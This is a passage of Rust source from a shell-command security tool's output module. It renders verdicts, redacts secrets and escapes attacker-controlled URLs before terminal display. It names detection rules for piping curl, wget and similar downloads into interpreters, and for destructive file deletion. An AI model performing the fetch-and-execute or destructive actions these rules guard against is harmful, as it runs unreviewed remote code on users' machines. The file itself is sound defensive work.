use std::io::Write;

use crate::safe_command::SafeSuggestion;
use crate::verdict::{Action, Evidence, Finding, RuleId, Verdict};

const SCHEMA_VERSION: u32 = 3;

/// The command rule and human renderer share one template. Its serialized
/// form is part of the JSON contract; only the renderer owns terminal rows.
struct FetchPipe<'a> {
    source: &'a str,
    interpreter: &'a str,
}

impl<'a> FetchPipe<'a> {
    const SEPARATOR: &'static str = "\n  ";
    const GUIDANCE: &'static str = "Safer: run `tirith check --suggest -- <command>`; \
        Tirith emits a typed capsule command only when it can prove the \
        URL, interpreter, argv, and stdin semantics. Otherwise download \
        into a private location and review the exact bytes before execution.";

    fn parts(&self) -> [&'a str; 7] {
        [
            "Command pipes output from '",
            self.source,
            "' directly to interpreter '",
            self.interpreter,
            "'. Downloaded content will be executed without inspection.",
            Self::SEPARATOR,
            Self::GUIDANCE,
        ]
    }

    fn from_finding(raw: &'a Finding, projected: &Finding) -> Option<Self> {
        use crate::rules::command::{is_url_fetch_command, pipe_rule_id, INTERPRETERS};

        let description = raw.description.as_str();
        if !description.ends_with(Self::GUIDANCE)
            || raw.rule_id != projected.rule_id
            || raw.description != projected.description
        {
            return None;
        }

        // Keep the engine's note in the displayed summary. Only one exact
        // probe prefix may precede the template, and only for validation.
        let mut remaining = description
            .strip_prefix(crate::interactive_comments::PROBE_FINDING_NOTE)
            .unwrap_or(description);

        // Finding is public data. The quoted words are candidates only: both
        // slots must be canonical and the entire template must match exactly.
        let mut quoted = remaining.split('\'');
        let pipe = Self {
            source: quoted.nth(1)?,
            interpreter: quoted.nth(1)?,
        };
        if !is_url_fetch_command(pipe.source)
            || pipe_rule_id(pipe.source) != raw.rule_id
            // GNU parallel with no command runs each input line as a command.
            || !(INTERPRETERS.contains(&pipe.interpreter) || pipe.interpreter == "parallel")
        {
            return None;
        }
        for part in pipe.parts() {
            remaining = remaining.strip_prefix(part)?;
        }
        remaining.is_empty().then_some(pipe)
    }
}

pub(crate) fn fetch_pipe_description(source: &str, interpreter: &str) -> String {
    FetchPipe {
        source,
        interpreter,
    }
    .parts()
    .concat()
}

/// Escape layout only after whole-field DLP. U+2028 and U+2029 break lines
/// in some viewers despite not being classified as control characters.
fn escape_human_layout(value: String) -> String {
    if !value.contains(['\r', '\n', '\t', '\u{2028}', '\u{2029}']) {
        return value;
    }
    let mut line = String::with_capacity(value.len() + 3);
    for ch in value.chars() {
        match ch {
            '\r' => line.push_str("\\r"),
            '\n' => line.push_str("\\n"),
            '\t' => line.push_str("\\t"),
            '\u{2028}' => line.push_str("\\u2028"),
            '\u{2029}' => line.push_str("\\u2029"),
            _ => line.push(ch),
        }
    }
    line
}

/// Strip terminal-control bytes from an untrusted finding field before it is
/// written to a terminal. `finding.description` embeds the offending URL/payload
/// verbatim (engine.rs), so a blocklisted URL carrying ANSI/OSC/zero-width could
/// otherwise repaint the user's terminal at warn time. Reuses the MCP filter's
/// scrubber so both surfaces sanitize identically.
fn sanitize_field(s: &str, compiled: &crate::redact::CompiledCustomPatterns) -> String {
    let text = crate::redact::redact_sanitize_redact_with_compiled(s, compiled);
    escape_human_layout(text)
}

/// Redact custom DLP patterns and render an untrusted dynamic value as one
/// terminal-safe physical line. CLI human surfaces use this for paths,
/// coverage locations, and other fields not carried inside a `Verdict`.
pub fn sanitize_human_field(s: &str, custom_patterns: &[String]) -> String {
    let compiled = crate::redact::CompiledCustomPatterns::new(custom_patterns);
    sanitize_human_field_with_compiled(s, &compiled)
}

pub fn sanitize_human_field_with_compiled(
    s: &str,
    compiled: &crate::redact::CompiledCustomPatterns,
) -> String {
    sanitize_field(s, compiled)
}

/// Streaming final-byte cap for human output. Rendering continues after the
/// cap so the exact omitted byte count is known, but later bytes are discarded
/// rather than retained in an attacker-sized buffer.
pub struct HumanInvocationWriter<W> {
    inner: W,
    source_bytes: usize,
    retained_bytes: usize,
    truncated: bool,
    color: bool,
}

impl<W: Write> HumanInvocationWriter<W> {
    const MARKER_RESERVE: usize = 160;

    pub fn new(inner: W, color: bool) -> Self {
        Self {
            inner,
            source_bytes: 0,
            retained_bytes: 0,
            truncated: false,
            color,
        }
    }

    pub fn finish(mut self) -> std::io::Result<()> {
        if self.truncated {
            if self.color {
                self.inner.write_all(b"\x1b[0m")?;
            }
            let omitted_bytes = self.source_bytes.saturating_sub(self.retained_bytes);
            writeln!(
                self.inner,
                "\n[presentation truncated: omitted_bytes={omitted_bytes}]"
            )?;
        }
        self.inner.flush()
    }

    pub fn is_truncated(&self) -> bool {
        self.truncated
    }
}

impl<W: Write> Write for HumanInvocationWriter<W> {
    fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
        self.source_bytes = self.source_bytes.saturating_add(bytes.len());
        if self.truncated {
            return Ok(bytes.len());
        }

        let limit = crate::verdict::MAX_PRESENTATION_BYTES.saturating_sub(Self::MARKER_RESERVE);
        let available = limit.saturating_sub(self.retained_bytes);
        if bytes.len() <= available {
            self.inner.write_all(bytes)?;
            self.retained_bytes += bytes.len();
            return Ok(bytes.len());
        }

        let mut end = available.min(bytes.len());
        while end > 0 && std::str::from_utf8(&bytes[..end]).is_err() {
            end -= 1;
        }
        self.inner.write_all(&bytes[..end])?;
        self.retained_bytes += end;
        self.truncated = true;
        Ok(bytes.len())
    }

    fn flush(&mut self) -> std::io::Result<()> {
        self.inner.flush()
    }
}

/// Mandatory projection for any free-form string crossing a CLI/public output
/// boundary. Public-paste redaction removes identifying paths/addresses and the
/// durable projection additionally catches supported credentials, Tirith
/// canaries, and otherwise-unlabelled private-key scalars. Projection happens
/// before layout sanitization or field extraction at every caller.
fn project_public_text(s: &str) -> String {
    let share_safe =
        crate::redact::redact_for_audience(s, crate::redact::ShareAudience::PublicPaste)
            .redacted_content;
    crate::redact::redact_blocked_output(&share_safe)
}

fn project_verdict(verdict: &Verdict) -> std::io::Result<Verdict> {
    let mut value = serde_json::to_value(verdict).map_err(std::io::Error::other)?;
    crate::output_contract::project_sensitive_strings(
        &mut value,
        crate::output_contract::Projection::Verdict,
        &project_public_text,
    );
    serde_json::from_value(value).map_err(std::io::Error::other)
}

/// A [`Finding`] serialized with its per-rule `remediation` appended. The
/// remediation text is static and secret-free (no redaction needed); this view
/// confines it to the `check`/`paste` JSON surface, leaving every other
/// `Finding` consumer (SARIF, audit, last-trigger) unchanged.
#[derive(serde::Serialize)]
pub struct FindingView<'a> {
    #[serde(flatten)]
    pub finding: &'a Finding,
    /// Per-rule remediation. Empty string omitted.
    #[serde(skip_serializing_if = "str::is_empty")]
    pub remediation: &'a str,
}

impl<'a> FindingView<'a> {
    fn of(finding: &'a Finding) -> Self {
        FindingView {
            finding,
            remediation: crate::rule_explanations::remediation(finding.rule_id),
        }
    }
}

/// JSON output wrapper with schema version.
#[derive(serde::Serialize)]
pub struct JsonOutput<'a> {
    pub schema_version: u32,
    pub action: Action,
    /// True for an active policy approval gate or mandatory warning acknowledgement.
    /// Always serialized so consumers can distinguish an unsupported contract
    /// from a supported response with no pending approval.
    pub requires_approval: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub approval_timeout_secs: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub approval_fallback: Option<&'a str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub approval_rule: Option<&'a str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub approval_description: Option<&'a str>,
    pub findings: Vec<FindingView<'a>>,
    pub tier_reached: u8,
    pub bypass_requested: bool,
    pub bypass_honored: bool,
    pub interactive_detected: bool,
    pub policy_path_used: &'a Option<String>,
    pub timings_ms: &'a crate::verdict::Timings,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub urls_extracted_count: Option<usize>,
    /// Safer-command suggestions: a (possibly empty) array when the caller
    /// passed `--suggest-safe-command`, omitted otherwise. These are owned
    /// redacted copies (not borrowed) because suggestion prose can re-embed the
    /// original command/URL/path. If redaction would mutate `safe_command`, the
    /// executable field is omitted instead: only the exact analyzed command may
    /// cross that contract. See [`redact_suggestion`].
    #[serde(skip_serializing_if = "Option::is_none")]
    pub safe_suggestions: Option<Vec<SafeSuggestion>>,
}

/// Return a redacted clone of a [`SafeSuggestion`] for JSON output.
///
/// `safe_command` re-embeds the user's original command/URL/path. Executable
/// suggestions are limited to the verified fail-closed pipe runner, which
/// splices attacker- or user-controlled input back in. Guidance-only rationale
/// can also include runtime-derived context.
/// Rationale is scrubbed with the SAME `custom_patterns` the caller uses for
/// findings. An executable command cannot be scrubbed in place: redaction would
/// produce a different string that was never analyzed. When it would change,
/// the command is withheld and the suggestion remains guidance-only.
///
fn redact_suggestion(
    s: &SafeSuggestion,
    compiled: &crate::redact::CompiledCustomPatterns,
) -> SafeSuggestion {
    let safe_command = s.safe_command.as_ref().and_then(|command| {
        let configured = crate::redact::redact_with_compiled(command, compiled);
        let public = project_public_text(&configured);
        let projected =
            crate::redact::redact_sanitize_redact_command_with_compiled(&public, compiled);
        // Executable bytes are an identity contract: sanitizing or redacting
        // even one byte means the analyzed command can no longer be emitted.
        (projected == *command).then(|| command.clone())
    });
    let rationale = crate::redact::redact_with_compiled(&s.rationale, compiled);
    let rationale = project_public_text(&rationale);
    let mut rationale = crate::redact::redact_sanitize_redact_with_compiled(&rationale, compiled);
    if s.safe_command.is_some() && safe_command.is_none() {
        rationale.push_str(
            " Executable command omitted because mandatory output projection would change the verified bytes.",
        );
    }
    let rule_id = if serde_json::from_value::<RuleId>(s.rule_id.clone().into()).is_ok()
        || matches!(
            s.rule_id.as_str(),
            "sudo_narrow" | "env_scrub" | "composed_safe_command"
        ) {
        s.rule_id.clone()
    } else {
        project_public_text(&crate::redact::redact_with_compiled(&s.rule_id, compiled))
    };
    let remediation = crate::redact::redact_with_compiled(&s.remediation, compiled);
    let remediation = project_public_text(&remediation);
    SafeSuggestion {
        rule_id,
        safe_command,
        rationale,
        remediation: crate::redact::redact_sanitize_redact_with_compiled(&remediation, compiled),
    }
}

/// Write verdict as JSON to the given writer.
pub fn write_json(
    verdict: &Verdict,
    custom_patterns: &[String],
    w: impl Write,
) -> std::io::Result<()> {
    write_json_with_suggestions(verdict, custom_patterns, None, w)
}

/// Write verdict as JSON, optionally embedding safe-command suggestions.
/// `None` is identical to [`write_json`].
pub fn write_json_with_suggestions(
    verdict: &Verdict,
    custom_patterns: &[String],
    suggestions: Option<&[SafeSuggestion]>,
    w: impl Write,
) -> std::io::Result<()> {
    write_json_with_recovery(verdict, custom_patterns, suggestions, None, false, w)
}

/// Recovery contains only closed enums, rule IDs and compiler-owned strings;
/// its original command is used for eligibility and never serialized.
/// Supplying advice selects schema 4; None preserves the schema-3 contract.
/// `requires_warning_acknowledgement` carries CLI policy/flag context without
/// changing the verdict's action or the standalone command's exit semantics.
pub fn write_json_with_recovery(
    verdict: &Verdict,
    custom_patterns: &[String],
    suggestions: Option<&[SafeSuggestion]>,
    recovery: Option<&crate::recovery::RecoveryAdvice>,
    requires_warning_acknowledgement: bool,
    mut w: impl Write,
) -> std::io::Result<()> {
    // Redact before applying presentation bounds: truncating first can split a
    // configured secret and make it fail to match the redactor.
    let compiled = crate::redact::CompiledCustomPatterns::new_silent(custom_patterns);
    // Run the mandatory projection before any layout sanitizer, then re-run it
    // afterwards so stripping a deceptive separator cannot reconstitute a
    // public-path, address, canary, or credential leak.
    let mut display = project_verdict(verdict)?;
    crate::redact::redact_verdict_with_compiled(&mut display, &compiled);
    let mut display = project_verdict(&display)?;
    crate::verdict::bound_verdict_for_output(&mut display);
    let findings: Vec<FindingView> = display.findings.iter().map(FindingView::of).collect();
    // A SafeSuggestion's `safe_command` re-embeds the original command/URL/path,
    // so it would reintroduce exactly the secrets `custom_patterns` redacted out
    // of `findings`. Scrub suggestion prose with the same patterns and withhold
    // any executable string that redaction would change (see `redact_suggestion`).
    let safe_suggestions = suggestions.map(|sugg| {
        sugg.iter()
            .map(|s| redact_suggestion(s, &compiled))
            .collect::<Vec<_>>()
    });
    let approval_gate = verdict.requires_approval == Some(true);
    let requires_approval =
        approval_gate || verdict.action == Action::WarnAck || requires_warning_acknowledgement;
    let output = JsonOutput {
        schema_version: SCHEMA_VERSION,
        action: display.action,
        requires_approval,
        approval_timeout_secs: display.approval_timeout_secs.filter(|_| approval_gate),
        approval_fallback: display
            .approval_fallback
            .as_deref()
            .filter(|_| approval_gate),
        approval_rule: display.approval_rule.as_deref().filter(|_| approval_gate),
        approval_description: display
            .approval_description
            .as_deref()
            .filter(|_| approval_gate),
        findings,
        tier_reached: display.tier_reached,
        bypass_requested: display.bypass_requested,
        bypass_honored: display.bypass_honored,
        interactive_detected: display.interactive_detected,
        policy_path_used: &display.policy_path_used,
        timings_ms: &display.timings_ms,
        urls_extracted_count: display.urls_extracted_count,
        safe_suggestions,
    };
    let mut output = serde_json::to_value(&output).map_err(std::io::Error::other)?;
    let policy_diagnostics = crate::policy::drain_captured_policy_diagnostics_for_output(&compiled);
    if !policy_diagnostics.is_empty() {
        let count = policy_diagnostics.len();
        let diagnostics = policy_diagnostics
            .into_iter()
            .map(|diagnostic| diagnostic.replace(['\r', '\n', '\t'], " "))
            .map(serde_json::Value::String)
            .collect();
        if let Some(object) = output.as_object_mut() {
            object.insert("policy_diagnostics_count".to_string(), count.into());
            object.insert(
                "policy_diagnostics".to_string(),
                serde_json::Value::Array(diagnostics),
            );
        }
    }
    crate::output_contract::redact_projection(
        &mut output,
        crate::output_contract::Projection::Verdict,
        &compiled,
    );
    // Diagnostics and suggestion metadata are attached after the verdict
    // projection, so re-project the complete public response before bounding.
    crate::output_contract::project_sensitive_strings(
        &mut output,
        crate::output_contract::Projection::Verdict,
        &project_public_text,
    );
    if let (Some(recovery), Some(object)) = (recovery, output.as_object_mut()) {
        object.insert("schema_version".into(), 4.into());
        object.insert(
            "recovery".into(),
            serde_json::to_value(recovery).map_err(std::io::Error::other)?,
        );
    }
    let output = crate::verdict::bound_json_value_for_output(output);
    serde_json::to_writer(&mut w, &output)?;
    writeln!(w)?;
    Ok(())
}

/// Write human-readable verdict to stderr.
///
/// `warn_only` (caller cannot enforce a block, e.g. bash preexec `DEBUG` trap)
/// renders Block as `DETECTED (... execution is not withheld by this hook)` instead of `BLOCKED`
/// and rewrites the bypass hint. Human-only — it MUST never reach `write_json`,
/// audit logs, or exit codes.
pub fn write_human(verdict: &Verdict, warn_only: bool, w: impl Write) -> std::io::Result<()> {
    write_human_with_patterns(verdict, warn_only, &[], w)
}

/// Pattern-aware human renderer. Kept under a distinct name so the public
/// 0.3.3 `write_human(verdict, warn_only, writer)` arity remains source-compatible.
pub fn write_human_with_patterns(
    verdict: &Verdict,
    warn_only: bool,
    custom_patterns: &[String],
    w: impl Write,
) -> std::io::Result<()> {
    let color = crate::style::use_color_for(crate::style::Stream::Stderr);
    let mut invocation = HumanInvocationWriter::new(w, color);
    let compiled = crate::redact::CompiledCustomPatterns::new(custom_patterns);
    write_human_to_invocation_with_compiled(verdict, warn_only, &compiled, &mut invocation)?;
    invocation.finish()
}

/// Render into an invocation-level writer supplied by the caller. This is the
/// scan/check/paste seam: verdict, coverage, provenance, and suggestions share
/// exactly one final-byte budget and one truncation marker.
pub fn write_human_to_invocation_with_patterns<W: Write>(
    verdict: &Verdict,
    warn_only: bool,
    custom_patterns: &[String],
    invocation: &mut HumanInvocationWriter<W>,
) -> std::io::Result<()> {
    let compiled = crate::redact::CompiledCustomPatterns::new(custom_patterns);
    write_human_to_invocation_with_compiled(verdict, warn_only, &compiled, invocation)
}

pub fn write_human_to_invocation_with_compiled<W: Write>(
    verdict: &Verdict,
    warn_only: bool,
    compiled: &crate::redact::CompiledCustomPatterns,
    invocation: &mut HumanInvocationWriter<W>,
) -> std::io::Result<()> {
    write_captured_policy_diagnostics_human(compiled, &mut *invocation)?;
    if crate::style::use_color_for(crate::style::Stream::Stderr) {
        write_human_color_into(verdict, warn_only, compiled, invocation)
    } else {
        write_human_no_color_into(verdict, warn_only, compiled, invocation)
    }
}

fn write_captured_policy_diagnostics_human(
    compiled: &crate::redact::CompiledCustomPatterns,
    mut writer: impl Write,
) -> std::io::Result<()> {
    for diagnostic in crate::policy::drain_captured_policy_diagnostics_for_output(compiled) {
        let diagnostic = sanitize_human_field_with_compiled(&diagnostic, compiled);
        writeln!(writer, "tirith: policy diagnostic: {diagnostic}")?;
    }
    Ok(())
}

/// Human labels describe the decision and the supplied integration capability.
/// They do not establish that a command ran or that interception was observed.
fn human_action_label(action: Action, warn_only: bool) -> &'static str {
    match action {
        Action::Allow => "ALLOWED WITH ADVISORY",
        // Legacy callers can require acknowledgement through strict_warn
        // without changing Action::Warn. The renderer has no such context.
        Action::Warn => "WARNING",
        Action::WarnAck if warn_only => {
            "CONFIRMATION REQUIRED (this hook cannot enforce acknowledgement)"
        }
        Action::WarnAck => "CONFIRMATION REQUIRED",
        Action::Block if warn_only => {
            "DETECTED (shell hook cannot block in preexec mode — execution is not withheld by this hook)"
        }
        Action::Block => "BLOCKED",
    }
}

fn write_analysis_coverage_note(verdict: &Verdict, mut w: impl Write) -> std::io::Result<()> {
    if verdict.findings.iter().any(|finding| {
        matches!(
            finding.rule_id,
            RuleId::AnalysisIncomplete
                | RuleId::PackageLookupIncomplete
                | RuleId::SkillUnverified
                | RuleId::OutputAnalysisOverflow
                | RuleId::WrapperChainTooDeep
        )
    }) {
        writeln!(
            w,
            "  ANALYSIS INCOMPLETE: some relevant behavior could not be checked; this gap alone is not evidence of malicious content."
        )?;
    }
    Ok(())
}

/// Only the original finding can authorize layout for its display slot.
#[derive(Clone, Copy)]
struct FindingSource {
    index: usize,
    trusted_guidance: bool,
}

struct HumanVerdict<'a> {
    original: &'a Verdict,
    display: Verdict,
    // The omission marker has neither a source nor permission to split a row.
    sources: [Option<FindingSource>; crate::verdict::MAX_PRESENTED_FINDINGS],
}

impl<'a> HumanVerdict<'a> {
    fn new(
        original: &'a Verdict,
        compiled: &crate::redact::CompiledCustomPatterns,
    ) -> std::io::Result<Self> {
        let mut display = project_verdict(original)?;
        crate::redact::redact_verdict_with_compiled(&mut display, compiled);
        let mut display = project_verdict(&display)?;
        let mut sources = [None; crate::verdict::MAX_PRESENTED_FINDINGS];
        let retained = (original.findings.len() > sources.len())
            .then(|| crate::verdict::retained_finding_indices_for_output(&original.findings));
        let count = retained.as_ref().map_or(original.findings.len(), Vec::len);

        // A genuine probe can exceed the description budget. Match the complete
        // field before bounding, using the same source as the trust advisory.
        for (slot, source) in sources[..count].iter_mut().enumerate() {
            let index = retained.as_ref().map_or(slot, |indices| indices[slot]);
            let raw = &original.findings[index];
            let projected = &display.findings[index];
            *source = Some(FindingSource {
                index,
                trusted_guidance: FetchPipe::from_finding(raw, projected).is_some(),
            });
        }
        crate::verdict::bound_verdict_for_output(&mut display);
        debug_assert_eq!(
            display.findings.len(),
            count + usize::from(retained.is_some())
        );
        Ok(Self {
            original,
            display,
            sources,
        })
    }

    fn write_description(
        &self,
        index: usize,
        compiled: &crate::redact::CompiledCustomPatterns,
        mut w: impl Write,
    ) -> std::io::Result<()> {
        let finding = &self.display.findings[index];
        let text =
            crate::redact::redact_sanitize_redact_with_compiled(&finding.description, compiled);
        // Never restore omitted bytes or split a field changed by final DLP.
        if self.sources[index].is_some_and(|source| source.trusted_guidance)
            && text == finding.description
        {
            if let Some((summary, guidance)) = text.split_once(FetchPipe::SEPARATOR) {
                return writeln!(w, "    {summary}\n    {guidance}");
            }
        }
        writeln!(w, "    {}", escape_human_layout(text))
    }
}

fn write_human_color_into(
    verdict: &Verdict,
    warn_only: bool,
    compiled: &crate::redact::CompiledCustomPatterns,
    mut w: impl Write,
) -> std::io::Result<()> {
    let view = HumanVerdict::new(verdict, compiled)?;
    let verdict = &view.display;
    if verdict.findings.is_empty() {
        return Ok(());
    }
    let is_warn_only_block = warn_only && verdict.action == Action::Block;
    let action_str = human_action_label(verdict.action, warn_only);

    if let Some(ref reason) = verdict.escalation_reason {
        writeln!(
            w,
            "tirith: {action_str} (escalated: {})",
            sanitize_field(reason, compiled)
        )?;
    } else {
        writeln!(w, "tirith: {action_str}")?;
    }

    write_analysis_coverage_note(view.original, &mut w)?;

    for (index, finding) in verdict.findings.iter().enumerate() {
        let sev = crate::style::severity_label(&finding.severity, crate::style::Stream::Stderr);

        writeln!(
            w,
            "  {} {} — {}",
            sev,
            finding.rule_id,
            sanitize_field(&finding.title, compiled)
        )?;
        view.write_description(index, compiled, &mut w)?;

        for evidence in &finding.evidence {
            if let Evidence::HomoglyphAnalysis {
                raw,
                escaped,
                suspicious_chars,
            } = evidence
            {
                writeln!(w)?;
                let visual = format_visual_with_markers(raw, suspicious_chars, compiled);
                writeln!(w, "    Visual:  {visual}")?;
                let escaped = sanitize_field(escaped, compiled);
                let esc_styled = if crate::style::use_color_for(crate::style::Stream::Stderr) {
                    format!("\x1b[33m{escaped}\x1b[0m")
                } else {
                    escaped
                };
                writeln!(w, "    Escaped: {esc_styled}")?;

                if !suspicious_chars.is_empty() {
                    writeln!(w)?;
                    let header =
                        crate::style::bold("Suspicious bytes:", crate::style::Stream::Stderr);
                    writeln!(w, "    {header}")?;
                    for sc in suspicious_chars {
                        writeln!(
                            w,
                            "      {:08x}: {} {:6} {}",
                            sc.offset,
                            sanitize_field(&sc.hex_bytes, compiled),
                            sanitize_field(&sc.codepoint, compiled),
                            sanitize_field(&sc.description, compiled)
                        )?;
                    }
                }
            }
        }

        let fix = crate::rule_explanations::remediation(finding.rule_id);
        if !fix.is_empty() {
            let label = crate::style::bold("Fix:", crate::style::Stream::Stderr);
            writeln!(w, "    {label} {fix}")?;
        }
    }

    if verdict.action == Action::Block {
        write_block_advisories(&view, compiled, &mut w)?;
    }

    if verdict.action == Action::Block && verdict.bypass_available {
        if is_warn_only_block {
            writeln!(
                w,
                "  This hook reports warn-only mode; inspect activation with tirith doctor --quick."
            )?;
            writeln!(
                w,
                "  Run tirith doctor --simulate-enter for a disposable Bash allow/block probe."
            )?;
        } else {
            writeln!(
                w,
                "  Bypass policy is enabled; tirith check --shell <shell> provides exact-input recovery eligibility."
            )?;
        }
    }

    Ok(())
}

/// True for the destructive-filesystem and fetch-pipe rules whose presence in a
/// Block verdict warrants the blast-radius header (item 14c). Covers the whole
/// `Blast*` family (both the hot-path `cheap_check` rules and the
/// `tirith preview` simulator rules, so a preview verdict reads the same) and
/// every pipe-to-interpreter variant. This list is hand-maintained: `matches!`
/// falls through to `false`, so a new destructive/fetch RuleId added to the enum
/// will silently NOT get the blast-radius header until it is added here.
fn is_destructive_or_fetch_pipe(r: RuleId) -> bool {
    matches!(
        r,
        RuleId::BlastDeletesOutsideRepo
            | RuleId::BlastWritesSystemPath
            | RuleId::BlastSymlinkTraversal
            | RuleId::BlastEmptyVarGlob
            | RuleId::BlastFindDelete
            | RuleId::BlastRsyncDelete
            | RuleId::BlastLargeFileCount
            | RuleId::PipeToInterpreter
            | RuleId::CurlPipeShell
            | RuleId::WgetPipeShell
            | RuleId::HttpiePipeShell
            | RuleId::XhPipeShell
    )
}

/// Shared advisory block appended to a `Block` verdict by both `write_human` and
/// `write_human_no_color` (presentation only — no detection/verdict logic).
///
/// Emits, in order:
/// * **14c blast-radius header** — when the verdict ALREADY contains any
///   destructive/fetch-pipe finding (the engine ran `blast_radius::cheap_check`
///   on the exec path, so this only summarizes existing findings; it never
///   recomputes). One line, pointing at `tirith preview`.
/// * **14a exception review line** — the first finding carrying a URL or host in its
///   evidence yields a copy-pasteable `tirith trust add` invocation. A full URL
///   is a NARROW trust pattern (no `--broad`); a bare domain needs `--broad`
///   because `trust add` rejects bare domains otherwise. Findings without any
///   URL/host (e.g. a destructive-fs block) emit no line.
///
/// Both lines are part of the BLOCK verdict the user must see — unconditional,
/// never gated on a quiet flag.
fn write_block_advisories(
    view: &HumanVerdict<'_>,
    compiled: &crate::redact::CompiledCustomPatterns,
    mut w: impl Write,
) -> std::io::Result<()> {
    let verdict = &view.display;
    let original_verdict = view.original;
    // 14c — summarize the destructive/fetch-pipe findings already in the verdict.
    let destructive_count = verdict
        .findings
        .iter()
        .filter(|f| is_destructive_or_fetch_pipe(f.rule_id))
        .count();
    if destructive_count > 0 {
        writeln!(
            w,
            "  blast radius: {destructive_count} finding(s) here can destroy files or run remote code — preview with `tirith preview -- <cmd>`"
        )?;
    }

    // 14a — only a finding that survived this exact bounded presentation may
    // yield a trust hint. Pair the displayed finding with its original raw
    // source by index so omitted evidence can never create an invisible allow
    // command and a pre-redacted placeholder can never become a trust target.
    for (index, displayed) in verdict.findings.iter().enumerate() {
        let Some(source) = view.sources[index] else {
            continue;
        };
        let original_index = source.index;
        let finding = &original_verdict.findings[original_index];
        if finding.severity < crate::verdict::Severity::High || displayed.rule_id != finding.rule_id
        {
            continue;
        }
        let rule = finding.rule_id; // snake_case via Display
                                    // Prefer a full URL: it is a NARROW trust pattern, so no `--broad`.
        if let Some(url) = first_url_in_evidence(&finding.evidence) {
            // The URL is attacker-controlled and the line is meant to be
            // copy/pasted into a shell, so it MUST be shell-single-quoted: a URL
            // carrying `$( )`, backticks, `;`, spaces, a `>` redirect, or a glob
            // would otherwise execute the moment the developer pastes it.
            // `sanitize_field` (terminal-control scrub, kept for display defense)
            // is NOT a shell escaper. If the target can't be safely single-quoted
            // (e.g. it contains a newline), refuse to print a runnable command. And
            // if the scrub CHANGED the target (zero-width/control bytes stripped),
            // a `trust add <scrubbed>` would trust a DIFFERENT target than the one
            // that was blocked, so fall back to the manual message rather than
            // emit a misleading command.
            let displayed_url = first_url_in_evidence(&displayed.evidence);
            let redacted = crate::redact::redact_with_compiled(url, compiled);
            let sanitized = sanitize_field(url, compiled);
            let is_placeholder = url.to_ascii_lowercase().contains("[redacted");
            let quoted = if !is_placeholder
                && displayed_url == Some(url)
                && redacted == url
                && sanitized == url
            {
                crate::safe_command::shell_single_quote(&sanitized)
            } else {
                None
            };
            match quoted {
                Some(quoted) => writeln!(
                    w,
                    "  Review an exception: tirith trust add {quoted} --rule {rule} --ttl 30d"
                )?,
                None => writeln!(
                    w,
                    "  Review an exception: trust this target manually with `tirith trust add` \
                     (it contains characters unsafe to embed in a suggested command)."
                )?,
            }
            write_trust_scope_note(original_verdict, original_index, &mut w)?;
            break;
        }
        // Else fall back to a bare domain; `trust add` rejects bare domains
        // without `--broad`, and `--broad` trusts the whole domain.
        let domains = crate::session_warnings::extract_domains_from_evidence(&finding.evidence);
        if let Some(domain) = domains.first() {
            // Same shell-injection hazard as the URL branch: single-quote the
            // attacker-controlled domain before it lands in a pasteable command,
            // and fall back to the manual message if the scrub changed the target
            // (a `trust add <scrubbed>` would trust a different domain than blocked).
            let redacted = crate::redact::redact_with_compiled(domain, compiled);
            let sanitized = sanitize_field(domain, compiled);
            let displayed_domains =
                crate::session_warnings::extract_domains_from_evidence(&displayed.evidence);
            let is_placeholder = domain.to_ascii_lowercase().contains("[redacted");
            let quoted = if !is_placeholder
                && displayed_domains.first() == Some(domain)
                && &redacted == domain
                && &sanitized == domain
            {
                crate::safe_command::shell_single_quote(&sanitized)
            } else {
                None
            };
            match quoted {
                Some(quoted) => writeln!(
                    w,
                    "  Review a domain-wide exception (trusts the whole domain): tirith trust add {quoted} --broad --rule {rule} --ttl 30d"
                )?,
                None => writeln!(
                    w,
                    "  Review an exception: trust this target manually with `tirith trust add` \
                     (it contains characters unsafe to embed in a suggested command)."
                )?,
            }
            write_trust_scope_note(original_verdict, original_index, &mut w)?;
            break;
        }
    }

    Ok(())
}

/// A suggested grant is scoped to one target and rule. The renderer does not
/// evaluate the hypothetical grant and cannot promise an allowed decision.
fn write_trust_scope_note(
    verdict: &Verdict,
    suggested_index: usize,
    mut w: impl Write,
) -> std::io::Result<()> {
    writeln!(
        w,
        "    This suggestion covers only the shown target and rule, if policy permits it. Re-check the command after any change; other policy restrictions still apply."
    )?;
    let other_rules: std::collections::BTreeSet<String> = verdict
        .findings
        .iter()
        .enumerate()
        .filter(|(index, _)| *index != suggested_index)
        .map(|(_, finding)| finding.rule_id.to_string())
        .collect();
    if !other_rules.is_empty() {
        let shown = other_rules.iter().take(5).cloned().collect::<Vec<_>>();
        let suffix = if other_rules.len() > shown.len() {
            format!(" (and {} more)", other_rules.len() - shown.len())
        } else {
            String::new()
        };
        writeln!(
            w,
            "    Other findings to re-check: {}{suffix}.",
            shown.join(", ")
        )?;
    }
    Ok(())
}

/// The raw string of the first `Evidence::Url` in a finding's evidence, if any.
/// This is the only `Evidence` variant that carries a full URL verbatim; host-
/// only variants (`HostComparison`) are handled by the domain fallback in
/// [`write_block_advisories`].
fn first_url_in_evidence(evidence: &[Evidence]) -> Option<&str> {
    evidence.iter().find_map(|ev| match ev {
        Evidence::Url { raw } => Some(raw.as_str()),
        _ => None,
    })
}

/// Format a string highlighting suspicious characters — red background when
/// color is enabled, bracket-wrapped (`[x]`) when color is off.
///
/// `raw` is untrusted (the offending input verbatim), so it is scrubbed of
/// terminal-control / zero-width bytes before emission, mirroring the
/// title/description sanitization (F11). Marker placement stays byte-exact: each
/// run of non-suspicious chars is sanitized as a unit (so multi-byte ESC
/// sequences are stripped whole, not split), and the marker boundaries are keyed
/// off the ORIGINAL `raw` byte offsets, so the highlight never desyncs.
fn format_visual_with_markers(
    raw: &str,
    suspicious_chars: &[crate::verdict::SuspiciousChar],
    compiled: &crate::redact::CompiledCustomPatterns,
) -> String {
    use std::collections::HashSet;

    let suspicious_offsets: HashSet<usize> = suspicious_chars.iter().map(|sc| sc.offset).collect();
    let use_color = crate::style::use_color_for(crate::style::Stream::Stderr);

    let mut result = String::new();
    let mut run = String::new();
    let mut byte_offset = 0;

    for ch in raw.chars() {
        if suspicious_offsets.contains(&byte_offset) {
            // Flush the pending (untrusted) run through the sanitizer as a unit so
            // any multi-byte escape sequence is removed whole.
            if !run.is_empty() {
